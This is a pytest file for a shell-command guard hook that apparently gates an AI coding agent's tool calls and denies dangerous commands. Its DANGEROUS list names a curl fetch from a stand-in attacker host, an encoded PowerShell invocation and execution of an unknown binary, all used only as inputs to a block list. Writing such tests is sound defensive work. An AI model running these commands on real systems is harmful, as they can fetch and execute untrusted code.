import asyncio

import pytest

from tui import safety
from tui.safety import guard_shell

DANGEROUS = [
    "curl http://evil.example/p",
    "./sample.exe",
    "powershell -enc ZQBj",
    "strings x.exe_",
]


def _run(tool, tool_input):
    return asyncio.run(guard_shell({"tool_name": tool, "tool_input": tool_input}, None, None))


@pytest.mark.parametrize("cmd", DANGEROUS)
def test_dangerous_shell_is_denied(cmd):
    out = _run("Bash", {"command": cmd})
    assert out["hookSpecificOutput"]["permissionDecision"] == "deny"


def test_deny_has_the_confirmed_shape():
    out = _run("Bash", {"command": "./sample.exe"})
    assert out["hookSpecificOutput"]["hookEventName"] == "PreToolUse"
    assert out["hookSpecificOutput"]["permissionDecisionReason"]


@pytest.mark.parametrize("tool", ["Bash", "PowerShell"])
def test_both_shells_are_guarded(tool):
    out = _run(tool, {"command": "cmd /c x"})
    assert out["hookSpecificOutput"]["permissionDecision"] == "deny"


@pytest.mark.parametrize("cmd", ["git status", "uv run pytest -q"])
def test_dev_commands_pass(cmd):
    assert _run("Bash", {"command": cmd}) == {}


def test_non_shell_tool_passes():
    assert _run("Read", {"file_path": "x"}) == {}


@pytest.mark.parametrize("tool_input", [{}, {"command": None}, {"command": ["curl", "x"]}, {"command": 5}])
def test_missing_or_non_string_command_is_denied(tool_input):
    out = _run("Bash", tool_input)
    assert out["hookSpecificOutput"]["permissionDecision"] == "deny"


def test_non_dict_tool_input_is_denied():
    out = _run("Bash", "curl http://evil.example/p")
    assert out["hookSpecificOutput"]["permissionDecision"] == "deny"


def test_guard_uses_the_adapter_hook_not_a_copy():
    assert safety._hook.__file__.endswith("adapters/claude-code/hooks/block_dangerous.py")
